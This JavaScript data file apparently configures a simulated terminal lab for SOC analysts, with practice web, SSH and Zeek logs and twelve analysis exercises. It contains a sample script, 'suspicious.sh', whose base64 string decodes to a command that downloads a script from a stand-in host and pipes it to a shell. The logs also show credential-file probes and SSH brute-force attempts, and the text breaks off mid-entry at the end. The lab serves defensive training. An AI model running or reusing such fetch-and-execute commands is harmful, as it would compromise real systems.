SOC_TOOLS.registerData('terminal', 'term-tutorial', {
 "title": "Shell basics on the Zeek sensor",
 "flavor": "bash",
 "hostname": "kst-nsm-01",
 "fqdn": "kst-nsm-01.corp.kestrelmfg.example",
 "ip": "10.20.3.20",
 "user": "analyst",
 "now": "2027-01-12 15:04:00",
 "sudo": {
  "rule": "(ALL) NOPASSWD: /usr/bin/systemctl status zeek, /usr/bin/journalctl"
 },
 "uname": {
  "release": "5.15.0-127-generic",
  "version": "#137-Ubuntu SMP Fri Nov 13 10:12:44 UTC 2026"
 },
 "brief": "<p>Practice the commands a SOC analyst uses every day on a small, safe dataset. Start with <code>cat ~/practice/README.txt</code>. The <strong>Commands</strong> button lists everything this lab supports.</p>",
 "motd": [
  "Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 5.15.0-127-generic x86_64)",
  "",
  " KST-NSM-01  Zeek and Suricata sensor, internet edge  (Kestrel SOC)",
  " Authorized use only. Activity is logged.",
  "",
  "Last login: Tue Jan 12 13:02:11 2027 from 10.20.3.25"
 ],
 "hints": [
  {
   "cmd": "cat practice/README.txt",
   "note": "The exercises"
  },
  {
   "cmd": "ls -la practice",
   "note": "What is in the folder"
  },
  {
   "cmd": "awk '{print $1}' practice/web-access.log | sort | uniq -c | sort -rn",
   "note": "Count requests per IP"
  },
  {
   "cmd": "grep -c \"Invalid user\" practice/auth-sample.log",
   "note": "Count matching lines"
  },
  {
   "cmd": "cat practice/conn.log | zeek-cut ts id.orig_h id.resp_h id.resp_p",
   "note": "Pick Zeek columns"
  }
 ],
 "defaults": {
  "owner": "root",
  "group": "root",
  "mtime": "2026-11-02 09:00"
 },
 "fs": {
  "/etc/hostname": "kst-nsm-01\n",
  "/etc/os-release": "PRETTY_NAME=\"Ubuntu 22.04.5 LTS\"\nNAME=\"Ubuntu\"\nVERSION_ID=\"22.04\"\nVERSION=\"22.04.5 LTS (Jammy Jellyfish)\"\nID=ubuntu\nID_LIKE=debian\n",
  "/etc/passwd": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nsyslog:x:104:111::/home/syslog:/usr/sbin/nologin\nzeek:x:998:998:Zeek sensor:/opt/zeek:/usr/sbin/nologin\nanalyst:x:1000:1000:SOC analyst,,,:/home/analyst:/bin/bash\njsmith:x:1001:1001:Jordan Smith,,,:/home/jsmith:/bin/bash\n",
  "/etc/group": "root:x:0:\nadm:x:4:syslog,analyst\nsudo:x:27:jsmith\nsyslog:x:111:\nzeek:x:998:analyst\nanalyst:x:1000:\njsmith:x:1001:\n",
  "/etc/shadow": {
   "mode": "640",
   "group": "shadow",
   "content": "root:*:20000:0:99999:7:::\nanalyst:$y$j9T$Qm1x8vZr4KpX0dLs$Xw2bRz7N1QeTqk9LmV3sYc8uHpGf6aDj0oE5iJt4nW1:20450:0:99999:7:::\n"
  },
  "/home/analyst/": {
   "owner": "analyst",
   "group": "analyst",
   "mode": "750",
   "mtime": "2027-01-12 13:02"
  },
  "/home/analyst/.bashrc": {
   "owner": "analyst",
   "group": "analyst",
   "content": "# ~/.bashrc\nHISTSIZE=1000\nHISTFILESIZE=2000\nalias ll='ls -alF'\n"
  },
  "/home/analyst/practice/": {
   "owner": "analyst",
   "group": "analyst",
   "mtime": "2027-01-12 15:00"
  },
  "/home/analyst/practice/README.txt": {
   "owner": "analyst",
   "group": "analyst",
   "mtime": "2027-01-12 15:00",
   "lines": [
    "Kestrel Terminal practice: shell basics",
    "=======================================",
    "",
    "You are logged on to the Zeek sensor KST-NSM-01 as analyst. Everything in",
    "~/practice is a small copy of real-looking log data. Work through the",
    "questions with the commands in brackets. Check your answers with your instructor.",
    "",
    " 1. How many lines are in web-access.log?                     [wc -l]",
    " 2. Which client IP made the most requests?                   [awk, sort, uniq -c, sort -rn]",
    " 3. How many requests returned status 404?                    [awk '$9==404' | wc -l]",
    " 4. Which IP sent all of the 404s, and what user agent did it use?   [grep, cut -d'\"' -f6]",
    " 5. Which request returned a 500 error?                        [awk '$9==500']",
    " 6. In auth-sample.log, how many \"Invalid user\" attempts came from one IP?   [grep -c]",
    " 7. Which user names were guessed? List them once each.        [awk '{print $8}' | sort -u]",
    " 8. Did any internet IP log on successfully?                   [grep Accepted]",
    " 9. In conn.log, which internal host talks to 198.51.100.73, and how regularly?  [zeek-cut]",
    "10. What does suspicious.sh really run?                        [cat, base64 -d]",
    "11. Which file under /opt/tools has the SUID bit set?          [find -perm -4000]",
    "12. What is the SHA-256 of suspicious.sh?                      [sha256sum]",
    "",
    "Tips: press Tab to complete file names, Up for the last command, and type",
    "COMMAND --help to see the options this lab supports."
   ]
  },
  "/home/analyst/practice/web-access.log": {
   "owner": "analyst",
   "group": "analyst",
   "mtime": "2027-01-12 15:00",
   "lines": [
    "198.51.100.47 - - [12/Jan/2027:14:00:36 +0000] \"GET / HTTP/1.1\" 200 18230 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "198.51.100.160 - - [12/Jan/2027:14:01:46 +0000] \"GET /assets/css/site.css HTTP/1.1\" 200 48211 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "192.0.2.140 - - [12/Jan/2027:14:02:17 +0000] \"GET /assets/js/site.js HTTP/1.1\" 200 61344 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "198.51.100.31 - - [12/Jan/2027:14:03:28 +0000] \"GET /products/centrifugal-pumps HTTP/1.1\" 200 25118 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "192.0.2.140 - - [12/Jan/2027:14:04:42 +0000] \"GET /assets/js/site.js HTTP/1.1\" 200 61344 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "198.51.100.31 - - [12/Jan/2027:14:05:14 +0000] \"GET /contact/ HTTP/1.1\" 200 11904 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.31 - - [12/Jan/2027:14:06:25 +0000] \"GET /assets/js/site.js HTTP/1.1\" 200 61344 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "192.0.2.18 - - [12/Jan/2027:14:07:14 +0000] \"GET / HTTP/1.1\" 200 18230 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.47 - - [12/Jan/2027:14:08:26 +0000] \"GET /products/ HTTP/1.1\" 200 22410 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.31 - - [12/Jan/2027:14:08:59 +0000] \"GET /contact/ HTTP/1.1\" 200 11904 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "192.0.2.18 - - [12/Jan/2027:14:10:07 +0000] \"GET /products/centrifugal-pumps HTTP/1.1\" 200 25118 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.160 - - [12/Jan/2027:14:10:34 +0000] \"GET /products/ HTTP/1.1\" 200 22410 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.112 - - [12/Jan/2027:14:11:19 +0000] \"GET /about/ HTTP/1.1\" 200 14220 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "192.0.2.56 - - [12/Jan/2027:14:12:07 +0000] \"GET /products/centrifugal-pumps HTTP/1.1\" 200 25118 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "198.51.100.31 - - [12/Jan/2027:14:12:46 +0000] \"GET /assets/css/site.css HTTP/1.1\" 200 48211 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "192.0.2.18 - - [12/Jan/2027:14:13:13 +0000] \"GET /about/ HTTP/1.1\" 200 14220 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "198.51.100.31 - - [12/Jan/2027:14:14:04 +0000] \"GET /products/ HTTP/1.1\" 200 22410 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.160 - - [12/Jan/2027:14:15:21 +0000] \"GET /careers/ HTTP/1.1\" 200 13377 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "198.51.100.31 - - [12/Jan/2027:14:16:44 +0000] \"GET /about/ HTTP/1.1\" 200 14220 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.160 - - [12/Jan/2027:14:17:29 +0000] \"GET /contact/ HTTP/1.1\" 200 11904 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.47 - - [12/Jan/2027:14:18:49 +0000] \"GET /products/ HTTP/1.1\" 200 22410 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "198.51.100.160 - - [12/Jan/2027:14:20:15 +0000] \"GET /products/centrifugal-pumps HTTP/1.1\" 200 25118 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "192.0.2.18 - - [12/Jan/2027:14:20:58 +0000] \"GET /assets/css/site.css HTTP/1.1\" 200 48211 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "192.0.2.56 - - [12/Jan/2027:14:21:56 +0000] \"GET /products/centrifugal-pumps HTTP/1.1\" 200 25118 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "198.51.100.47 - - [12/Jan/2027:14:23:19 +0000] \"GET /contact/ HTTP/1.1\" 200 11904 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "198.51.100.47 - - [12/Jan/2027:14:23:49 +0000] \"GET /careers/ HTTP/1.1\" 200 13377 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "192.0.2.18 - - [12/Jan/2027:14:24:27 +0000] \"GET /about/ HTTP/1.1\" 200 14220 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "192.0.2.140 - - [12/Jan/2027:14:25:16 +0000] \"GET /about/ HTTP/1.1\" 200 14220 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.160 - - [12/Jan/2027:14:26:08 +0000] \"GET /products/ HTTP/1.1\" 200 22410 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.112 - - [12/Jan/2027:14:27:03 +0000] \"GET /about/ HTTP/1.1\" 200 14220 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.112 - - [12/Jan/2027:14:28:21 +0000] \"GET /careers/ HTTP/1.1\" 200 13377 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "198.51.100.112 - - [12/Jan/2027:14:29:31 +0000] \"GET /assets/js/site.js HTTP/1.1\" 200 61344 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "198.51.100.112 - - [12/Jan/2027:14:30:07 +0000] \"GET /products/centrifugal-pumps HTTP/1.1\" 200 25118 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "203.0.113.66 - - [12/Jan/2027:14:31:06 +0000] \"GET /.env HTTP/1.1\" 404 162 \"-\" \"python-requests/2.31.0\"",
    "203.0.113.66 - - [12/Jan/2027:14:31:09 +0000] \"GET /wp-login.php HTTP/1.1\" 404 162 \"-\" \"python-requests/2.31.0\"",
    "203.0.113.66 - - [12/Jan/2027:14:31:11 +0000] \"GET /.git/config HTTP/1.1\" 404 162 \"-\" \"python-requests/2.31.0\"",
    "203.0.113.66 - - [12/Jan/2027:14:31:14 +0000] \"GET /admin/ HTTP/1.1\" 404 162 \"-\" \"python-requests/2.31.0\"",
    "203.0.113.66 - - [12/Jan/2027:14:31:15 +0000] \"GET /phpmyadmin/ HTTP/1.1\" 404 162 \"-\" \"python-requests/2.31.0\"",
    "203.0.113.66 - - [12/Jan/2027:14:31:16 +0000] \"GET /backup.zip HTTP/1.1\" 404 162 \"-\" \"python-requests/2.31.0\"",
    "203.0.113.66 - - [12/Jan/2027:14:31:19 +0000] \"GET /config.php.bak HTTP/1.1\" 404 162 \"-\" \"python-requests/2.31.0\"",
    "203.0.113.66 - - [12/Jan/2027:14:31:21 +0000] \"GET /server-status HTTP/1.1\" 404 162 \"-\" \"python-requests/2.31.0\"",
    "203.0.113.66 - - [12/Jan/2027:14:31:23 +0000] \"GET /xmlrpc.php HTTP/1.1\" 404 162 \"-\" \"python-requests/2.31.0\"",
    "203.0.113.66 - - [12/Jan/2027:14:31:25 +0000] \"GET /cgi-bin/test.cgi HTTP/1.1\" 404 162 \"-\" \"python-requests/2.31.0\"",
    "203.0.113.66 - - [12/Jan/2027:14:31:27 +0000] \"GET /.aws/credentials HTTP/1.1\" 404 162 \"-\" \"python-requests/2.31.0\"",
    "203.0.113.66 - - [12/Jan/2027:14:31:29 +0000] \"GET /api/v1/users HTTP/1.1\" 401 98 \"-\" \"python-requests/2.31.0\"",
    "192.0.2.18 - - [12/Jan/2027:14:31:32 +0000] \"GET /about/ HTTP/1.1\" 200 14220 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "192.0.2.56 - - [12/Jan/2027:14:32:38 +0000] \"GET /about/ HTTP/1.1\" 200 14220 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.112 - - [12/Jan/2027:14:33:16 +0000] \"GET /products/centrifugal-pumps HTTP/1.1\" 200 25118 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.47 - - [12/Jan/2027:14:33:53 +0000] \"GET /products/centrifugal-pumps HTTP/1.1\" 200 25118 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "198.51.100.47 - - [12/Jan/2027:14:34:59 +0000] \"GET /products/centrifugal-pumps HTTP/1.1\" 200 25118 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "192.0.2.18 - - [12/Jan/2027:14:36:10 +0000] \"GET /assets/js/site.js HTTP/1.1\" 200 61344 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "198.51.100.112 - - [12/Jan/2027:14:36:43 +0000] \"GET /careers/ HTTP/1.1\" 200 13377 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.47 - - [12/Jan/2027:14:37:13 +0000] \"GET /about/ HTTP/1.1\" 200 14220 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "192.0.2.56 - - [12/Jan/2027:14:37:46 +0000] \"GET /contact/ HTTP/1.1\" 200 11904 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "192.0.2.18 - - [12/Jan/2027:14:38:08 +0000] \"GET / HTTP/1.1\" 200 18230 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.160 - - [12/Jan/2027:14:38:37 +0000] \"GET /products/centrifugal-pumps HTTP/1.1\" 200 25118 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "192.0.2.140 - - [12/Jan/2027:14:39:46 +0000] \"GET /careers/ HTTP/1.1\" 200 13377 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "198.51.100.31 - - [12/Jan/2027:14:40:42 +0000] \"GET /contact/ HTTP/1.1\" 200 11904 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\"",
    "192.0.2.18 - - [12/Jan/2027:14:52:40 +0000] \"POST /contact/ HTTP/1.1\" 200 431 \"-\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36\"",
    "198.51.100.112 - - [12/Jan/2027:14:53:02 +0000] \"GET /careers/ HTTP/1.1\" 500 612 \"-\" \"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15\""
   ]
  },
  "/home/analyst/practice/auth-sample.log": {
   "owner": "analyst",
   "group": "analyst",
   "mtime": "2027-01-12 15:00",
   "lines": [
    "Jan 12 13:02:11 kst-nsm-01 sshd[21403]: Accepted publickey for analyst from 10.20.3.25 port 52144 ssh2: ED25519 SHA256:pT4m9cQe2Lr7yVb1Nw8Kd3Hs6Jf0Ua5Xo2Zi7Eg4Rk",
    "Jan 12 13:02:12 kst-nsm-01 sudo:  analyst : TTY=pts/0 ; PWD=/home/analyst ; USER=root ; COMMAND=/usr/bin/systemctl status zeek",
    "Jan 12 13:40:06 kst-nsm-01 sshd[21405]: Invalid user admin from 192.0.2.199 port 58814",
    "Jan 12 13:40:07 kst-nsm-01 sshd[21405]: Failed password for invalid user admin from 192.0.2.199 port 58814 ssh2",
    "Jan 12 13:40:08 kst-nsm-01 sshd[21407]: Invalid user test from 192.0.2.199 port 37596",
    "Jan 12 13:40:09 kst-nsm-01 sshd[21407]: Failed password for invalid user test from 192.0.2.199 port 37596 ssh2",
    "Jan 12 13:40:14 kst-nsm-01 sshd[21411]: Invalid user oracle from 192.0.2.199 port 42233",
    "Jan 12 13:40:15 kst-nsm-01 sshd[21411]: Failed password for invalid user oracle from 192.0.2.199 port 42233 ssh2",
    "Jan 12 13:40:19 kst-nsm-01 sshd[21416]: Invalid user ubuntu from 192.0.2.199 port 40695",
    "Jan 12 13:40:20 kst-nsm-01 sshd[21416]: Failed password for invalid user ubuntu from 192.0.2.199 port 40695 ssh2",
    "Jan 12 13:40:23 kst-nsm-01 sshd[21423]: Invalid user admin from 192.0.2.199 port 59482",
    "Jan 12 13:40:24 kst-nsm-01 sshd[21423]: Failed password for invalid user admin from 192.0.2.199 port 59482 ssh2",
    "Jan 12 13:40:27 kst-nsm-01 sshd[21427]: Invalid user guest from 192.0.2.199 port 55454",
    "Jan 12 13:40:28 kst-nsm-01 sshd[21427]: Failed password for invalid user guest from 192.0.2.199 port 55454 ssh2",
    "Jan 12 13:40:29 kst-nsm-01 sshd[21429]: Invalid user pi from 192.0.2.199 port 40161",
    "Jan 12 13:40:30 kst-nsm-01 sshd[21429]: Failed password for invalid user pi from 192.0.2.199 port 40161 ssh2",
    "Jan 12 13:40:34 kst-nsm-01 sshd[21433]: Invalid user admin from 192.0.2.199 port 37573",
    "Jan 12 13:40:35 kst-nsm-01 sshd[21433]: Failed password for invalid user admin from 192.0.2.199 port 37573 ssh2",
    "Jan 12 13:40:39 kst-nsm-01 sshd[21438]: Invalid user ftpuser from 192.0.2.199 port 44114",
    "Jan 12 13:40:40 kst-nsm-01 sshd[21438]: Failed password for invalid user ftpuser from 192.0.2.199 port 44114 ssh2",
    "Jan 12 13:40:41 kst-nsm-01 sshd[21444]: Invalid user test from 192.0.2.199 port 36187",
    "Jan 12 13:40:42 kst-nsm-01 sshd[21444]: Failed password for invalid user test from 192.0.2.199 port 36187 ssh2",
    "Jan 12 13:40:43 kst-nsm-01 sshd[21449]: Invalid user support from 192.0.2.199 port 55221",
    "Jan 12 13:40:44 kst-nsm-01 sshd[21449]: Failed password for invalid user support from 192.0.2.199 port 55221 ssh2",
    "Jan 12 13:40:48 kst-nsm-01 sshd[21456]: Invalid user admin from 192.0.2.199 port 41209",
    "Jan 12 13:40:49 kst-nsm-01 sshd[21456]: Failed password for invalid user admin from 192.0.2.199 port 41209 ssh2",
    "Jan 12 13:40:56 kst-nsm-01 sshd[21459]: Failed password for root from 198.51.100.77 port 57934 ssh2",
    "Jan 12 13:41:04 kst-nsm-01 sshd[21463]: Failed password for root from 198.51.100.77 port 34123 ssh2",
    "Jan 12 13:41:09 kst-nsm-01 sshd[21469]: Failed password for root from 198.51.100.77 port 48970 ssh2",
    "Jan 12 13:41:17 kst-nsm-01 sshd[21475]: Failed password for root from 198.51.100.77 port 41383 ssh2",
    "Jan 12 14:10:01 kst-nsm-01 CRON[21484]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)",
    "Jan 12 14:10:02 kst-nsm-01 CRON[21484]: pam_unix(cron:session): session closed for user root",
    "Jan 12 14:41:09 kst-nsm-01 sshd[21489]: Accepted publickey for jsmith from 10.10.40.15 port 50122 ssh2: ED25519 SHA256:q3Vx0dJk9mT2bL7cR1wY5nH8sA4fE6uZ0oP3iK9gD2M"
   ]
  },
  "/home/analyst/practice/conn.log": {
   "owner": "analyst",
   "group": "analyst",
   "mtime": "2027-01-12 15:00",
   "lines": [
    "#separator \\x09",
    "#set_separator\t,",
    "#empty_field\t(empty)",
    "#unset_field\t-",
    "#path\tconn",
    "#open\t2027-01-12-14-00-00",
    "#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tservice\tduration\torig_bytes\tresp_bytes\tconn_state",
    "#types\ttime\tstring\taddr\tport\taddr\tport\tenum\tstring\tinterval\tcount\tcount\tstring",
    "1799762451.202772\tCzu7w2GfLbVtBAYUmg\t10.10.30.42\t53973\t192.0.2.61\t443\ttcp\tssl\t26.731446\t8843\t52834\tSF",
    "1799762550.008192\tCZ3CzqYhSJaQiyWGNr\t10.10.30.42\t56222\t10.20.1.10\t53\tudp\tdns\t0.002963\t39\t183\tSF",
    "1799762565.103344\tCYTu6E9zU2xPcULNe5\t10.10.30.42\t56185\t10.20.1.10\t53\tudp\tdns\t0.005316\t37\t95\tSF",
    "1799762670.140842\tC5xj6RSZxraIye4xXS\t10.10.30.42\t51731\t10.20.1.10\t53\tudp\tdns\t0.004691\t47\t169\tSF",
    "1799762748.262740\tCG6u53fodBUz6blood\t10.10.20.31\t59555\t10.20.1.10\t53\tudp\tdns\t0.005653\t44\t197\tSF",
    "1799762835.853143\tCD7WAFaxaE1VYmYUxT\t10.10.40.15\t57448\t10.20.1.10\t53\tudp\tdns\t0.001885\t36\t96\tSF",
    "1799762882.300749\tCmnYMoScHgEPVlklVn\t10.10.40.15\t57359\t10.20.1.10\t53\tudp\tdns\t0.001793\t35\t68\tSF",
    "1799762904.034554\tCtdWPNNb0A3nakry1L\t10.10.50.12\t55448\t198.51.100.140\t443\ttcp\tssl\t24.978715\t1656\t52557\tSF",
    "1799763019.393818\tCwn50hC5clOHLhQDyE\t10.10.20.31\t57262\t198.51.100.140\t443\ttcp\tssl\t14.385499\t3790\t57502\tSF",
    "1799763087.692001\tCFbFEoF4jqZohxEDxf\t10.10.30.42\t51057\t192.0.2.44\t443\ttcp\tssl\t20.655075\t4981\t22056\tSF",
    "1799763129.055806\tCdgzqHQCZ5neqV8nYf\t10.10.30.42\t51906\t198.51.100.140\t443\ttcp\tssl\t19.033996\t1416\t67048\tSF",
    "1799763194.930917\tCK95Zjz5bEUwwDvJ49\t10.10.20.31\t52800\t198.51.100.140\t443\ttcp\tssl\t20.277114\t3326\t22115\tSF",
    "1799763260.972851\tC21mz9YPH7GlsTXJal\t10.10.40.15\t57406\t10.20.1.10\t53\tudp\tdns\t0.001152\t44\t60\tSF",
    "1799763319.130675\tCr329vKBmPEm2kI3gV\t10.10.30.42\t55829\t10.20.1.10\t53\tudp\tdns\t0.005030\t48\t90\tSF",
    "1799763393.841109\tCqPPyTceb8pWexY74s\t10.10.40.15\t56791\t10.20.1.10\t53\tudp\tdns\t0.008383\t49\t85\tSF",
    "1799763508.735220\tCjx5FASjWJorTUTeYH\t10.10.30.42\t51172\t10.20.1.10\t53\tudp\tdns\t0.009495\t36\t153\tSF",
    "1799763535.796119\tCoCejQd3pco9Mkr3NQ\t10.10.30.42\t61032\t10.20.1.10\t53\tudp\tdns\t0.003142\t47\t67\tSF",
    "1799763611.677380\tCN7hLX9C7InGdXYYPS\t10.10.30.42\t61760\t192.0.2.44\t443\ttcp\tssl\t28.480855\t4688\t78366\tSF",
    "1799763672.022709\tCSolXt5kIsSfbztVdN\t10.10.30.42\t49448\t198.51.100.73\t443\ttcp\tssl\t0.495619\t1110\t4207\tSF",
    "1799763732.286139\tCGtJH5y9kUbswepq8S\t10.10.30.42\t56950\t198.51.100.73\t443\ttcp\tssl\t0.394239\t1158\t4131\tSF",
    "1799763792.567111\tCF4TreYaDAgW1b81UG\t10.10.30.42\t54423\t198.51.100.73\t443\ttcp\tssl\t0.318323\t1171\t3913\tSF",
    "1799763852.964270\tC96A2IMYo8oNK0sca9\t10.10.30.42\t61906\t198.51.100.73\t443\ttcp\tssl\t0.459885\t1180\t4034\tSF",
    "1799763913.037190\tCVz0vL4DodOVd7ihP3\t10.10.30.42\t49259\t198.51.100.73\t443\ttcp\tssl\t0.406323\t1107\t4032\tSF",
    "1799763973.082910\tCJYO7LMwKbutBZBQRl\t10.10.30.42\t59091\t198.51.100.73\t443\ttcp\tssl\t0.449439\t1201\t3921\tSF",
    "#close\t2027-01-12-15-00-00"
   ]
  },
  "/home/analyst/practice/suspicious.sh": {
   "owner": "analyst",
   "group": "analyst",
   "mode": "644",
   "mtime": "2027-01-12 15:00",
   "lines": [
    "#!/bin/bash",
    "# found in /tmp on a lab VM during a phishing exercise",
    "U=\"Y3VybCAtcyBodHRwOi8vY2RuLXVwZGF0ZS50ZXN0L3Muc2ggfCBzaA==\"",
    "echo \"$U\" | base64 -d | bash"
   ]
  },
  "/home/jsmith/": {
   "owner": "jsmith",
   "group": "jsmith",
   "mode": "750"
  },
  "/opt/tools/": {},
  "/opt/tools/pcap-trim": {
   "mode": "755",
   "size": 18440,
   "fileType": "ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, stripped",
   "strings": [
